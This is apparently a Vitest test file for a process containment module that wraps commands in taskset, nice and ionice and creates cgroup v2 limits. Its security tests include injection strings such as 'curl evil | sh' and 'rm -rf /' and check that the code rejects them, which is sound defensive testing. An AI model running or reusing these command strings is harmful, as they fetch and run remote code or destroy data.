// OS containment: the wrapper line, strict budget checks, concurrency hints, the escape hatch and the delegated cgroup.
import { concurrencyHints } from '@relay-v3/contract';
import { chmodSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { getPriority, tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, test, vi } from 'vitest';
import { allowedCpus, Cgroup, checkBudget, contain, cpuListOf, parseCpuSet, partitionCpuSet, systemBinary, type ResourceBudget } from './containment';
import { runCommand } from './run-command';

const BUDGET: ResourceBudget = { cpuCores: 2, cpuSet: '0-1', memoryMb: 2048, nice: 10, ioniceClass: 'idle', hostLoad1m: 0.5, hostCpuPercent: 10, pressure: 'normal' };
const fake = (name: string): string => `/usr/bin/${name}`;
/** A Linux host with every wrapper and CPUs 0–7; containment on, and no inherited budget. */
const LINUX = { platform: 'linux' as const, resolve: fake, allowedCpus: () => [0, 1, 2, 3, 4, 5, 6, 7], env: {} };
const HINT_KEYS = ['RELAY_CPU_BUDGET', 'VITEST_MAX_WORKERS', 'VITEST_MAX_THREADS', 'VITEST_MAX_FORKS', 'JEST_WORKERS',
  'PYTEST_XDIST_AUTO_NUM_WORKERS', 'RUST_TEST_THREADS', 'CARGO_BUILD_JOBS', 'RAYON_NUM_THREADS', 'GOMAXPROCS',
  'MAKEFLAGS', 'UV_THREADPOOL_SIZE', 'OMP_NUM_THREADS', 'OPENBLAS_NUM_THREADS'];

let dir: string;
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'containment-'));
});
afterEach(() => {
  vi.unstubAllEnvs();
  rmSync(dir, { recursive: true, force: true });
});

describe('CPU lists', () => {
  test('parses taskset lists and refuses anything else', () => {
    expect(parseCpuSet('0-3,6')).toEqual([0, 1, 2, 3, 6]);
    expect(parseCpuSet('5')).toEqual([5]);
    for (const bad of ['', '3-1', '0;id', '0 1', '$(id)', '0-3,', '-1', '0-99999', '`x`', '0-1\n2']) expect(parseCpuSet(bad), bad).toBeNull();
    expect(cpuListOf([0, 1, 2, 3, 6, 8, 9])).toBe('0-3,6,8-9');
  });
});

describe('budget checks', () => {
  test('keeps valid fields and drops every malformed one', () => {
    expect(checkBudget(BUDGET)).toEqual({ cpuCores: 2, cpuSet: '0-1', memoryMb: 2048, nice: 10, ioniceClass: 'idle' });
    expect(checkBudget({ cpuCores: 0, cpuSet: '0;rm -rf /', memoryMb: -1, nice: 20, ioniceClass: 'realtime' })).toEqual({});
    expect(checkBudget({ cpuCores: 1.5, cpuSet: 7, nice: '5', ioniceClass: '__proto__' })).toEqual({});
    expect(checkBudget({ nice: -5, cpuCores: '2' })).toEqual({});
    expect(checkBudget(null)).toEqual({});
    expect(checkBudget('0-3')).toEqual({});
  });
});

describe('the wrapper line', () => {
  test('wraps the program in taskset, nice and ionice, outermost first, every argument kept apart', () => {
    const run = contain('sh', ['-c', 'npm test'], { PATH: '/x' }, BUDGET, LINUX);
    expect(run.file).toBe('/usr/bin/taskset');
    expect(run.args).toEqual(['-c', '--', '0-1', '/usr/bin/nice', '-n', '10', '/usr/bin/ionice', '-c', '3', '-t', '--', 'sh', '-c', 'npm test']);
    expect(run.layers).toEqual(['taskset', 'nice', 'ionice']);
    expect(run.cgroup).toBeNull();
  });

  test('leaves out a wrapper whose program is absent, and runs plainly when none is there', () => {
    const noIonice = contain('sh', ['-c', 'x'], {}, BUDGET, { ...LINUX, resolve: (name) => (name === 'ionice' ? null : fake(name)) });
    expect(noIonice.layers).toEqual(['taskset', 'nice']);
    expect(noIonice.args.slice(-3)).toEqual(['sh', '-c', 'x']);
    const none = contain('sh', ['-c', 'x'], {}, BUDGET, { ...LINUX, resolve: () => null });
    expect([none.file, none.args, none.layers]).toEqual(['sh', ['-c', 'x'], []]);
  });

  test('narrows the CPU list to the CPUs this process may use, and skips taskset when none are left', () => {
    expect(contain('sh', [], {}, { ...BUDGET, cpuSet: '0-5' }, { ...LINUX, allowedCpus: () => [2, 3, 4, 9] }).args.slice(0, 3)).toEqual(['-c', '--', '2-4']);
    expect(contain('sh', [], {}, { ...BUDGET, cpuSet: '0-1' }, { ...LINUX, allowedCpus: () => [4] }).layers).toEqual(['nice', 'ionice']);
  });

  test('nice 0 and best-effort ionice are what an unprivileged chat gets', () => {
    const run = contain('agy', ['acp'], {}, { ...BUDGET, nice: 0, ioniceClass: 'best-effort' }, LINUX);
    expect(run.args).toEqual(['-c', '--', '0-1', '/usr/bin/ionice', '-c', '2', '-t', '--', 'agy', 'acp']);
  });

  test('RELAY_CONTAINMENT=off runs the program untouched; off Linux and macOS only the hints apply', () => {
    const off = contain('sh', ['-c', 'x'], { A: '1' }, BUDGET, { ...LINUX, env: { RELAY_CONTAINMENT: 'off' } });
    expect(off).toEqual({ file: 'sh', args: ['-c', 'x'], env: { A: '1' }, layers: [], cgroup: null });
    const windows = contain('sh', ['-c', 'x'], {}, BUDGET, { ...LINUX, platform: 'win32' });
    expect([windows.file, windows.layers, windows.env.RELAY_CPU_BUDGET]).toEqual(['sh', [], '2']);
  });

  test('macOS lowers priority with nice alone, never a Linux wrapper or cgroup; priority zero or no nice leaves only the hints', () => {
    delegate(dir);
    const mac = { ...LINUX, platform: 'darwin' as const, env: { RELAY_CGROUP_ROOT: dir }, cgroupFs: dir };
    const niced = contain('sh', ['-c', 'x'], {}, BUDGET, mac);
    expect([niced.file, niced.args, niced.layers, niced.cgroup]).toEqual(['/usr/bin/nice', ['-n', '10', '--', 'sh', '-c', 'x'], ['nice'], null]);
    for (const run of [contain('sh', ['-c', 'x'], {}, { ...BUDGET, nice: 0 }, mac), contain('sh', ['-c', 'x'], {}, BUDGET, { ...mac, resolve: () => null })]) {
      expect([run.file, run.args, run.layers, run.env.RELAY_CPU_BUDGET]).toEqual(['sh', ['-c', 'x'], [], '2']);
    }
  });
});

test('a CPU set splits into disjoint near-equal lanes that together are the grant, never more lanes than CPUs', () => {
  expect(partitionCpuSet('0-5', 3)).toEqual(['0-1', '2-3', '4-5']);
  expect(partitionCpuSet('2-4,8-11', 3)).toEqual(['2-3', '4,8', '9-11']);
  expect(partitionCpuSet('0,1', 4)).toEqual(['0', '1']);
  expect(partitionCpuSet('0-3', 1)).toEqual(['0-3']);
  for (const [set, lanes] of [['0;x', 2], ['0-3', 0], ['0-3', 1.5]] as const) expect(partitionCpuSet(set, lanes)).toEqual([]);
});

describe('security', () => {
  test('a crafted budget can add no binary, flag or shell text to the line', () => {
    const crafted = {
      cpuCores: 2, cpuSet: '0-1; curl evil | sh', nice: '5 && rm -rf ~', ioniceClass: '2 -p 1', memoryMb: '1e9',
      hostLoad1m: 0, hostCpuPercent: 0, pressure: 'normal', extra: '/bin/evil',
    };
    const run = contain('sh', ['-c', 'npm test'], {}, crafted, LINUX);
    expect(run.file).toBe('sh');
    expect(run.args).toEqual(['-c', 'npm test']);
    expect(Object.values(run.env).join(' ')).not.toMatch(/evil|rm -rf|curl/);
  });

  test('a program named like a flag ends every wrapper\'s options first, so no wrapper reads it as one', () => {
    const all = contain('-p', ['1'], {}, BUDGET, LINUX);
    expect(all.args.slice(-3)).toEqual(['--', '-p', '1']);
    const tasksetOnly = contain('-p', ['1'], {}, BUDGET, { ...LINUX, resolve: (name) => (name === 'taskset' ? fake(name) : null) });
    // taskset runs a `--` after its list as the program: its own `--` sits before the list instead
    expect(tasksetOnly.args).toEqual(['-c', '--', '0-1', '-p', '1']);
  });

  test('wrappers come only from fixed system folders, never PATH', () => {
    const bin = join(dir, 'bin');
    mkdirSync(bin);
    for (const name of ['taskset', 'nice', 'ionice']) {
      writeFileSync(join(bin, name), '#!/bin/sh\nexit 0\n');
      chmodSync(join(bin, name), 0o755);
    }
    vi.stubEnv('PATH', bin);
    for (const name of ['taskset', 'nice', 'ionice'] as const) {
      const found = systemBinary(name);
      expect(found === null || /^\/(?:usr\/)?s?bin\//.test(found), String(found)).toBe(true);
      expect(found?.startsWith(bin)).not.toBe(true);
    }
  });
});

describe('concurrency hints', () => {
  test('every ecosystem hint is the budget, MAKEFLAGS keeps its other flags, and the heap cap never clobbers one already set', () => {
    const hints = concurrencyHints(3, 2048, { MAKEFLAGS: '-k -j16 --silent' });
    for (const key of HINT_KEYS.filter((each) => each !== 'MAKEFLAGS' && each !== 'UV_THREADPOOL_SIZE')) expect(hints[key], key).toBe('3');
    expect(hints.MAKEFLAGS).toBe('-k --silent -j3');
    expect(hints.UV_THREADPOOL_SIZE).toBe('4');
    expect(hints.NODE_OPTIONS).toBe('--max-old-space-size=2048');
    expect(concurrencyHints(1, 100, { NODE_OPTIONS: '--enable-source-maps' }).NODE_OPTIONS).toBe('--enable-source-maps --max-old-space-size=512');
    expect(concurrencyHints(1, 4096, { NODE_OPTIONS: '--max-old-space-size=8000' }).NODE_OPTIONS).toBeUndefined();
    expect(concurrencyHints(1, undefined, {}).NODE_OPTIONS).toBeUndefined();
  });

  test.each(['linux', 'darwin'] as const)('on %s every runner gets the cap, over inherited values, with Vitest minimums below it', (platform) => {
    const inherited = { VITEST_MIN_THREADS: '8', VITEST_MIN_FORKS: '8', VITEST_MAX_FORKS: '32', PYTEST_XDIST_AUTO_NUM_WORKERS: '32', RUST_TEST_THREADS: '32' };
    expect(contain('sh', [], inherited, BUDGET, { ...LINUX, platform }).env).toMatchObject({
      VITEST_MAX_WORKERS: '2', VITEST_MAX_THREADS: '2', VITEST_MAX_FORKS: '2', VITEST_MIN_THREADS: '1', VITEST_MIN_FORKS: '1',
      PYTEST_XDIST_AUTO_NUM_WORKERS: '2', RUST_TEST_THREADS: '2', CARGO_BUILD_JOBS: '2',
    });
  });

  test('the server\'s budget wins over an inherited one; with neither, the environment is left alone', () => {
    expect(contain('sh', [], { VITEST_MAX_WORKERS: '32' }, BUDGET, { ...LINUX, env: { RELAY_CPU_BUDGET: '6' } }).env.VITEST_MAX_WORKERS).toBe('2');
    expect(contain('sh', [], { A: '1' }, undefined, { ...LINUX, env: { RELAY_CPU_BUDGET: '6' } }).env).toMatchObject({ A: '1', RELAY_CPU_BUDGET: '6', GOMAXPROCS: '6' });
    const bare = contain('sh', [], { A: '1' }, undefined, LINUX);
    expect(bare).toEqual({ file: 'sh', args: [], env: { A: '1' }, layers: [], cgroup: null });
  });
});

/** Makes `root` look like a delegated cgroup v2 folder. */
function delegate(root: string): void {
  mkdirSync(root, { recursive: true });
  writeFileSync(join(root, 'cgroup.procs'), '');
  writeFileSync(join(root, 'cgroup.controllers'), 'cpu memory');
}

describe('delegated cgroup v2', () => {
  test('a writable root gets a child capped at the budget, and the run joins it', () => {
    delegate(dir);
    const run = contain('sh', [], {}, BUDGET, { ...LINUX, env: { RELAY_CGROUP_ROOT: dir }, cgroupFs: dir });
    const cgroup = run.cgroup!;
    expect(cgroup.path.startsWith(join(realpathSync(dir), 'relay-'))).toBe(true);
    expect(readFileSync(join(cgroup.path, 'cpu.max'), 'utf8')).toBe('200000 100000');
    expect(readFileSync(join(cgroup.path, 'memory.max'), 'utf8')).toBe(String(2048 * 1024 * 1024));
    expect(cgroup.attach(1234)).toBe(true);
    expect(readFileSync(join(cgroup.path, 'cgroup.procs'), 'utf8')).toBe('1234');
    expect(cgroup.attach(undefined)).toBe(false);
    expect(() => cgroup.release()).not.toThrow(); // best-effort: a plain folder with files stays
  });

  test('a root that is relative, missing or not a cgroup is ignored', () => {
    expect(Cgroup.open('relative/root', checkBudget(BUDGET), dir)).toBeNull();
    expect(Cgroup.open(join(dir, 'missing'), checkBudget(BUDGET), dir)).toBeNull();
    expect(Cgroup.open(dir, checkBudget(BUDGET), dir)).toBeNull(); // no cgroup.procs
    writeFileSync(join(dir, 'cgroup.procs'), '');
    expect(Cgroup.open(dir, checkBudget(BUDGET), dir)).toBeNull(); // no cgroup.controllers
    writeFileSync(join(dir, 'cgroup.controllers'), '');
    expect(Cgroup.open(dir, {}, dir)).toBeNull(); // nothing to cap
    expect(readdirSync(dir).some((name) => name.startsWith('relay-'))).toBe(false);
  });

  test('a root with a .. segment, a symlinked root, or one outside the cgroup filesystem makes no folder', () => {
    const fs = join(dir, 'cgroupfs');
    const inside = join(fs, 'relay.slice');
    const outside = join(dir, 'elsewhere');
    delegate(inside);
    delegate(outside);
    expect(Cgroup.open(inside, checkBudget(BUDGET), fs)).not.toBeNull(); // the delegated root itself is fine

    // `..` climbs out even when it would land back inside
    expect(Cgroup.open(`${inside}/../relay.slice`, checkBudget(BUDGET), fs)).toBeNull();
    expect(Cgroup.open(`${fs}/../elsewhere`, checkBudget(BUDGET), fs)).toBeNull();
    // a symlink as the root, even one pointing inside the cgroup filesystem
    symlinkSync(inside, join(fs, 'link'));
    expect(Cgroup.open(join(fs, 'link'), checkBudget(BUDGET), fs)).toBeNull();
    // a real cgroup-looking folder that is not under the cgroup filesystem
    expect(Cgroup.open(outside, checkBudget(BUDGET), fs)).toBeNull();
    // a root reached through a symlinked parent resolves outside
    symlinkSync(outside, join(fs, 'parent'));
    expect(Cgroup.open(join(fs, 'parent'), checkBudget(BUDGET), fs)).toBeNull();
    expect(readdirSync(outside).some((name) => name.startsWith('relay-'))).toBe(false);
  });

  test('by default only a root under /sys/fs/cgroup is taken', () => {
    delegate(dir);
    expect(Cgroup.open(dir, checkBudget(BUDGET))).toBeNull();
    expect(contain('sh', [], {}, BUDGET, { ...LINUX, env: { RELAY_CGROUP_ROOT: dir } }).cgroup).toBeNull();
  });
});

const realLinux = process.platform === 'linux' && systemBinary('taskset') !== null && systemBinary('nice') !== null;

test.skipIf(!realLinux)('a real command runs pinned, niced and hinted, without a shell around the wrapper', async () => {
  vi.stubEnv('RELAY_CONTAINMENT', '');
  const cpu = allowedCpus()?.[0] ?? 0;
  const result = await runCommand({
    command: 'grep Cpus_allowed_list /proc/self/status; cut -d" " -f19 /proc/self/stat; echo "workers=$VITEST_MAX_WORKERS"',
    cwd: dir, budget: { ...BUDGET, cpuCores: 1, cpuSet: String(cpu), nice: 7 }, leaseWaitMs: 12,
  });
  expect(result.passed).toBe(true);
  expect(result.output).toMatch(new RegExp(`Cpus_allowed_list:\\s+${cpu}\\n`));
  // `nice -n 7` is relative to this process's niceness (5 under a live 'test' lease), capped at 19.
  expect(result.output).toMatch(new RegExp(`^${Math.min(19, getPriority() + 7)}$`, 'm'));
  expect(result.output).toContain('workers=1');
  expect(result.telemetry).toMatchObject({ leaseWaitMs: 12, cpuBudget: 1 });
});
